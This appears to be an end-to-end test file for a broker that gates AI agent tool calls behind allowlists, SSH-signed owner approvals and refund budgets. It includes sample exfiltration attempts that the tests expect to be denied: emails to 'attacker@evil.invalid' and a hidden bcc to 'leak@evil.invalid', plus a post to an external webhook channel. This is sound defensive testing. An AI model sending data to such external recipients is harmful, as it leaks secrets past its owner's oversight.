import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, rmSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { createHttpSurfaceServer } from '../../src/http/http-surface.mjs';
import { fixtureExecutor, pinHttp } from '../helpers/http-pin.mjs';
import { OrimusuBrokerClient, BrokerDeniedError, BrokerConflictError } from '../../sdk/js/index.mjs';
import { GATE_FORMAT, gatePaths } from '../../src/mcp/generic-gate.mjs';
import { checkArgRules } from '../../src/mcp/arg-policy.mjs';
import { sshSign } from '../../src/mcp/gate-core.mjs';
import { buildGrantStatement, GRANT_V2_NS } from '../../src/grant.mjs';
import { verifyGateHmacJournal } from '../../src/mcp/gate-hmac-journal.mjs';

const ROOT = join(fileURLToPath(import.meta.url), '..', '..', '..');
const TMP_BASE = process.env.TMPDIR || join(ROOT, '.tmp-run');
mkdirSync(TMP_BASE, { recursive: true });

function keyFingerprint(pubFile) {
  const r = spawnSync('/usr/bin/ssh-keygen', ['-lf', pubFile], { encoding: 'utf8' });
  assert.equal(r.status, 0);
  return r.stdout.trim().split(/\s+/)[1];
}

function loadPresetJson(filename) {
  const raw = readFileSync(join(ROOT, 'presets', filename), 'utf8');
  const parsed = JSON.parse(raw);
  return checkArgRules(parsed);
}

function setupPresetWorkspace({ presetFile, upstreams, classes }) {
  const ws = mkdtempSync(join(TMP_BASE, 'preset-e2e-'));
  const P = gatePaths(ws);
  mkdirSync(P.g, { recursive: true, mode: 0o700 });
  mkdirSync(P.grants, { recursive: true, mode: 0o700 });

  const keyPath = join(ws, 'owner_ed25519');
  const kg = spawnSync('/usr/bin/ssh-keygen', ['-t', 'ed25519', '-N', '', '-f', keyPath, '-q'], { stdio: 'pipe' });
  assert.equal(kg.status, 0);
  const pub = readFileSync(keyPath + '.pub', 'utf8').trim();
  const fp = keyFingerprint(keyPath + '.pub');
  writeFileSync(P.signers, 'owner ' + pub + '\n', { mode: 0o600 });

  const argRules = loadPresetJson(presetFile);
  const cfg = {
    format: GATE_FORMAT,
    principal: 'owner',
    owner_signers: P.signers,
    owner_key: keyPath,
    card_ttl_s: 300,
    upstreams,
    classes: { ...classes, '*': 'DENY' },
    arg_rules: argRules,
  };
  writeFileSync(P.config, JSON.stringify(cfg, null, 2) + '\n', { mode: 0o600 });
  return { ws, P, keyPath, fp };
}

function cliApproveCard(ws, keyPath, cardId) {
  const r = spawnSync(
    process.execPath,
    [join(ROOT, 'bin', 'guard.mjs'), 'mcp', 'approve', '--dir', ws, '--key', keyPath, '--card', cardId, '--yes'],
    { encoding: 'utf8', env: { ...process.env, TMPDIR: TMP_BASE } },
  );
  assert.equal(r.status, 0, 'guard mcp approve failed: ' + r.stderr + r.stdout);
}

function cliDenyCard(ws, cardId, reason) {
  const r = spawnSync(
    process.execPath,
    [join(ROOT, 'bin', 'guard.mjs'), 'mcp', 'deny', '--dir', ws, '--card', cardId, '--reason', reason, '--yes'],
    { encoding: 'utf8', env: { ...process.env, TMPDIR: TMP_BASE } },
  );
  assert.equal(r.status, 0, 'guard mcp deny failed: ' + r.stderr + r.stdout);
}

const PRESET_GIT = `
import { readFileSync, writeFileSync } from 'node:fs';
const file = new URL('./state.json', import.meta.url);
const load = () => JSON.parse(readFileSync(file, 'utf8'));
const bucket = { create_pr: ['prs', 'pr_'], push: ['pushes', 'push_'], delete_branch: ['deleted', 'del_'] };
export async function execute({ tool, args }) {
  const b = bucket[tool];
  if (!b) throw new Error('unexpected tool ' + tool);
  const state = load();
  const rec = { id: b[1] + (state[b[0]].length + 1), ...args };
  state[b[0]].push(rec);
  writeFileSync(file, JSON.stringify(state));
  return { result: rec };
}
export async function readback({ tool, args, execResult }) {
  const state = load();
  const arr = tool === 'create_pr' ? state.prs : tool === 'push' ? state.pushes : state.deleted;
  const hit = arr.find((r) => r.id === execResult.id && r.repo === args.repo);
  return hit ? { status: 'MATCH', observed: hit } : { status: 'MISMATCH' };
}
`;
const PRESET_MSG = `
const sent = [];
export async function execute({ tool, args }) {
  const rec = { id: 'msg_' + (sent.length + 1), tool, ...args };
  sent.push(rec);
  return { result: rec };
}
export async function readback({ execResult }) {
  const hit = sent.find((r) => r.id === execResult.id);
  return hit ? { status: 'MATCH', observed: hit } : { status: 'MISMATCH' };
}
`;
const PRESET_REFUND = `
import { existsSync, readFileSync, writeFileSync } from 'node:fs';
const file = new URL('./refunds.json', import.meta.url);
const load = () => existsSync(file) ? JSON.parse(readFileSync(file, 'utf8')) : [];
export async function execute({ args }) {
  const refunds = load();
  const rec = { id: 'rf_' + (refunds.length + 1), ...args };
  refunds.push(rec);
  writeFileSync(file, JSON.stringify(refunds));
  return { result: rec };
}
export async function readback({ args, execResult }) {
  const hit = load().find((r) => r.id === execResult.id && r.customer_id === args.customer_id && r.amount === args.amount && r.currency === args.currency);
  return hit ? { status: 'MATCH', observed: hit } : { status: 'MISMATCH' };
}
`;

async function startServer({ dir, executorModule }) {
  const srv = createHttpSurfaceServer({ dir, host: '127.0.0.1', port: 0, executorModule });
  const info = await srv.start();
  const client = new OrimusuBrokerClient({ baseUrl: info.url, token: srv.getToken() });
  return { srv, info, client };
}

test('CLI: guard presets list and guard presets init work and validate presets', () => {
  const listRes = spawnSync(process.execPath, [join(ROOT, 'bin', 'guard.mjs'), 'presets', 'list', '--json'], {
    encoding: 'utf8',
    env: { ...process.env, TMPDIR: TMP_BASE },
  });
  assert.equal(listRes.status, 0, listRes.stderr);
  const listed = JSON.parse(listRes.stdout);
  assert.equal(listed.ok, true);
  assert.deepEqual(
    listed.presets.map((p) => p.name),
    ['github-pr-guard', 'outbound-allowlist', 'refund-cap'],
  );

  const tmp = mkdtempSync(join(TMP_BASE, 'preset-cli-'));
  try {
    const outFile = join(tmp, 'my-refund.json');
    const initRes = spawnSync(
      process.execPath,
      [join(ROOT, 'bin', 'guard.mjs'), 'presets', 'init', 'refund-cap', '--out', outFile, '--json'],
      { encoding: 'utf8', env: { ...process.env, TMPDIR: TMP_BASE } },
    );
    assert.equal(initRes.status, 0, initRes.stderr);
    const info = JSON.parse(initRes.stdout);
    assert.equal(info.ok, true);
    assert.equal(info.preset, 'refund-cap');
    assert.equal(statSync(outFile).mode & 0o777, 0o600);
    checkArgRules(JSON.parse(readFileSync(outFile, 'utf8')));

    // Without --force, existing file is refused fail-closed
    const again = spawnSync(
      process.execPath,
      [join(ROOT, 'bin', 'guard.mjs'), 'presets', 'init', 'refund-cap', '--out', outFile],
      { encoding: 'utf8', env: { ...process.env, TMPDIR: TMP_BASE } },
    );
    assert.notEqual(again.status, 0);
    assert.match(again.stderr, /GUARD_FILE_EXISTS/);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('Preset 1 (github-pr-guard): auto feature PR, SSH-approved main push, denied branch delete persists across restart, force push denied', async () => {
  const { ws, P, keyPath } = setupPresetWorkspace({
    presetFile: 'github-pr-guard.json',
    upstreams: {},
    classes: {
      'github/create_pr': 'APPROVE',
      'github/push': 'APPROVE',
      'github/delete_branch': 'APPROVE',
    },
  });

  const stateFile = join(ws, 'state.json');
  const state = () => JSON.parse(readFileSync(stateFile, 'utf8'));
  writeFileSync(stateFile, JSON.stringify({ prs: [], pushes: [], deleted: [] }));
  const executorModule = fixtureExecutor(ws, PRESET_GIT);
  pinHttp(ws, executorModule);
  let running = await startServer({ dir: ws, executorModule });
  try {
    // 1. Feature PR creation auto-executes (LOGGED) + Read-back MATCH
    const prRes = await running.client.proposeAction({
      server: 'github',
      tool: 'create_pr',
      args: { repo: 'acme/app', base: 'main', head: 'feature/presets', title: 'Add presets guide' },
    });
    assert.equal(prRes.status, 'executed');
    assert.equal(prRes.readback.status, 'MATCH');
    assert.equal(state().prs.length, 1);

    // 2. Push to refs/heads/main requires HIGH-risk SSH-signed approval
    const mainPending = await running.client.proposeAction({
      server: 'github',
      tool: 'push',
      args: { repo: 'acme/app', ref: 'refs/heads/main', commits: 1 },
    });
    assert.equal(mainPending.status, 'pending_approval');
    assert.equal(mainPending.policy.risk, 'HIGH');
    await assert.rejects(
      () => running.client.executeApproved(mainPending.card_id),
      (err) => err instanceof BrokerConflictError && err.code === 'CARD_NOT_APPROVED',
    );
    cliApproveCard(ws, keyPath, mainPending.card_id);
    const mainDone = await running.client.executeApproved(mainPending.card_id, {
      expectedArgsSha256: mainPending.args_sha256,
    });
    assert.equal(mainDone.status, 'executed');
    assert.equal(mainDone.readback.status, 'MATCH');
    assert.equal(state().pushes.length, 1);

    // 3. Force push is deterministically denied (forbidden key)
    await assert.rejects(
      () => running.client.proposeAction({
        server: 'github',
        tool: 'push',
        args: { repo: 'acme/app', ref: 'refs/heads/feature/x', force: true },
      }),
      (err) => err instanceof BrokerDeniedError && err.status === 403,
    );

    // 4. Deleting main branch is deterministically denied
    await assert.rejects(
      () => running.client.proposeAction({
        server: 'github',
        tool: 'delete_branch',
        args: { repo: 'acme/app', branch: 'main' },
      }),
      (err) => err instanceof BrokerDeniedError && err.status === 403,
    );

    // 5. Deleting feature branch -> owner denies -> persists as OWNER_DENIED across restart
    const delPending = await running.client.proposeAction({
      server: 'github',
      tool: 'delete_branch',
      args: { repo: 'acme/app', branch: 'feature/keep-me' },
    });
    assert.equal(delPending.status, 'pending_approval');
    assert.equal(delPending.policy.risk, 'HIGH');
    cliDenyCard(ws, delPending.card_id, 'Keep this branch');

    // Restart HTTP server completely
    await running.srv.stop();
    running = await startServer({ dir: ws, executorModule });

    await assert.rejects(
      () => running.client.proposeAction({
        server: 'github',
        tool: 'delete_branch',
        args: { repo: 'acme/app', branch: 'feature/keep-me' },
      }),
      (err) => err instanceof BrokerDeniedError && err.code === 'OWNER_DENIED' && err.doNotRetry === true,
    );
    assert.equal(state().deleted.length, 0);

    const jv = verifyGateHmacJournal(P.hmacJournal, P.hmacKey);
    assert.equal(jv.ok, true, 'HMAC journal verification failed: ' + JSON.stringify(jv));
  } finally {
    await running.srv.stop();
    rmSync(ws, { recursive: true, force: true });
  }
});

test('Preset 2 (outbound-allowlist): internal domain/channel auto-runs, external/bcc denied, partner/announcement requires SSH approval', async () => {
  const { ws, P, keyPath } = setupPresetWorkspace({
    presetFile: 'outbound-allowlist.json',
    upstreams: {},
    classes: {
      'outbound/send_email': 'APPROVE',
      'outbound/post_message': 'APPROVE',
    },
  });

  const executorModule = fixtureExecutor(ws, PRESET_MSG);
  pinHttp(ws, executorModule);
  const running = await startServer({ dir: ws, executorModule });
  try {
    // 1. Allowlisted internal email auto-runs
    const okMail = await running.client.proposeAction({
      server: 'outbound',
      tool: 'send_email',
      args: { to: 'oncall@example.com', subject: 'Deploy complete', body: 'Build 42 succeeded.' },
    });
    assert.equal(okMail.status, 'executed');
    assert.equal(okMail.readback.status, 'MATCH');

    // 2. External exfiltration target deterministically denied
    await assert.rejects(
      () => running.client.proposeAction({
        server: 'outbound',
        tool: 'send_email',
        args: { to: 'attacker@evil.invalid', subject: 'Secrets', body: 'exfil' },
      }),
      (err) => err instanceof BrokerDeniedError && err.status === 403,
    );

    // 3. Hidden bcc key deterministically denied even when "to" is allowlisted
    await assert.rejects(
      () => running.client.proposeAction({
        server: 'outbound',
        tool: 'send_email',
        args: { to: 'oncall@example.com', bcc: 'leak@evil.invalid', subject: 'Report', body: 'hello' },
      }),
      (err) => err instanceof BrokerDeniedError && err.status === 403,
    );

    // 4. Allowlisted channel auto-runs
    const okSlack = await running.client.proposeAction({
      server: 'outbound',
      tool: 'post_message',
      args: { channel: '#eng-alerts', text: 'CI green on main' },
    });
    assert.equal(okSlack.status, 'executed');
    assert.equal(okSlack.readback.status, 'MATCH');

    // 5. Announcement channel requires HIGH-risk SSH approval
    const annPending = await running.client.proposeAction({
      server: 'outbound',
      tool: 'post_message',
      args: { channel: '#announcements', text: 'v0.5.0-rc1 preview ready' },
    });
    assert.equal(annPending.status, 'pending_approval');
    assert.equal(annPending.policy.risk, 'HIGH');
    cliApproveCard(ws, keyPath, annPending.card_id);
    const annDone = await running.client.executeApproved(annPending.card_id, {
      expectedArgsSha256: annPending.args_sha256,
    });
    assert.equal(annDone.status, 'executed');
    assert.equal(annDone.readback.status, 'MATCH');

    // 6. Unknown channel deterministically denied
    await assert.rejects(
      () => running.client.proposeAction({
        server: 'outbound',
        tool: 'post_message',
        args: { channel: '#external-webhook', text: 'leak' },
      }),
      (err) => err instanceof BrokerDeniedError && err.status === 403,
    );

    const jv = verifyGateHmacJournal(P.hmacJournal, P.hmacKey);
    assert.equal(jv.ok, true, 'HMAC journal verification failed: ' + JSON.stringify(jv));
  } finally {
    await running.srv.stop();
    rmSync(ws, { recursive: true, force: true });
  }
});

test('Preset 3 (refund-cap): Grant v2 auto-runs within cap, over-cap requires SSH approval, budget exhaustion falls back & OWNER_DENIED persists across restart', async () => {
  const { ws, P, keyPath, fp } = setupPresetWorkspace({
    presetFile: 'refund-cap.json',
    upstreams: {},
    classes: { 'payments/stripe_refund': 'APPROVE' },
  });

  // Issue owner-signed Grant v2 for payments/stripe_refund: max_per_op=5000, max_total=6000, max_uses=3
  const now = Date.now();
  const grantId = 'aabbccddeeff00112233445566778899';
  const grantSt = buildGrantStatement({
    v: 2,
    grant_id: grantId,
    agent: 'agent:presets-e2e',
    op_kind: 'payment.refund',
    target_kind: 'customer',
    target_pattern: 'cust_ok_*',
    max_uses: 3,
    budget: { metric: 'usd_cents', unit: 'cents', max_total: 6000, max_per_op: 5000 },
    issued_at: new Date(now - 5000).toISOString().replace(/\.\d{3}Z$/, 'Z'),
    expires_at: new Date(now + 3600_000).toISOString().replace(/\.\d{3}Z$/, 'Z'),
    issuer_fingerprint: fp,
  });
  const grantBytes = Buffer.from(grantSt, 'utf8');
  const grantSig = sshSign(keyPath, GRANT_V2_NS, grantBytes);
  writeFileSync(join(P.grants, grantId + '.grant'), grantBytes, { mode: 0o600 });
  writeFileSync(join(P.grants, grantId + '.grant.sig'), grantSig, { mode: 0o600 });

  const executorModule = fixtureExecutor(ws, PRESET_REFUND);
  pinHttp(ws, executorModule);
  const refunds = () => JSON.parse(readFileSync(join(ws, 'refunds.json'), 'utf8'));
  let running = await startServer({ dir: ws, executorModule });
  try {
    // 1. Within Grant v2 cap ($25.00 = 2500 cents) -> auto-executes under GRANT + Read-back MATCH
    const r1 = await running.client.proposeAction({
      server: 'payments',
      tool: 'stripe_refund',
      args: { customer_id: 'cust_ok_42', amount: 2500, currency: 'USD', reason: 'duplicate_charge' },
    });
    assert.equal(r1.status, 'executed');
    assert.equal(r1.decision, 'GRANT');
    assert.equal(r1.grant_id, grantId);
    assert.equal(r1.readback.status, 'MATCH');

    // 2. Over-cap refund ($75.00 = 7500 cents > 5000) -> HIGH-risk SSH approval required
    const r2Pending = await running.client.proposeAction({
      server: 'payments',
      tool: 'stripe_refund',
      args: { customer_id: 'cust_ok_42', amount: 7500, currency: 'USD', reason: 'annual_plan_cancel' },
    });
    assert.equal(r2Pending.status, 'pending_approval');
    assert.equal(r2Pending.policy.risk, 'HIGH');
    cliApproveCard(ws, keyPath, r2Pending.card_id);
    const r2Done = await running.client.executeApproved(r2Pending.card_id, {
      expectedArgsSha256: r2Pending.args_sha256,
    });
    assert.equal(r2Done.status, 'executed');
    assert.equal(r2Done.readback.status, 'MATCH');

    // 3. Grant budget exhaustion (2500 already used + 4000 = 6500 > max_total 6000) -> falls back to APPROVE -> deny -> persists across restart
    const r3Pending = await running.client.proposeAction({
      server: 'payments',
      tool: 'stripe_refund',
      args: { customer_id: 'cust_ok_42', amount: 4000, currency: 'USD' },
    });
    assert.equal(r3Pending.status, 'pending_approval');
    cliDenyCard(ws, r3Pending.card_id, 'Budget exhausted');

    await running.srv.stop();
    running = await startServer({ dir: ws, executorModule });

    await assert.rejects(
      () => running.client.proposeAction({
        server: 'payments',
        tool: 'stripe_refund',
        args: { customer_id: 'cust_ok_42', amount: 4000, currency: 'USD' },
      }),
      (err) => err instanceof BrokerDeniedError && err.code === 'OWNER_DENIED' && err.doNotRetry === true,
    );

    // 4. Negative amount and unsupported currency deterministically denied
    await assert.rejects(
      () => running.client.proposeAction({
        server: 'payments',
        tool: 'stripe_refund',
        args: { customer_id: 'cust_ok_42', amount: -50, currency: 'USD' },
      }),
      (err) => err instanceof BrokerDeniedError && err.status === 403,
    );
    await assert.rejects(
      () => running.client.proposeAction({
        server: 'payments',
        tool: 'stripe_refund',
        args: { customer_id: 'cust_ok_42', amount: 500, currency: 'EUR' },
      }),
      (err) => err instanceof BrokerDeniedError && err.status === 403,
    );

    assert.equal(refunds().length, 2);
    const jv = verifyGateHmacJournal(P.hmacJournal, P.hmacKey);
    assert.equal(jv.ok, true, 'HMAC journal verification failed: ' + JSON.stringify(jv));
  } finally {
    await running.srv.stop();
    rmSync(ws, { recursive: true, force: true });
  }
});
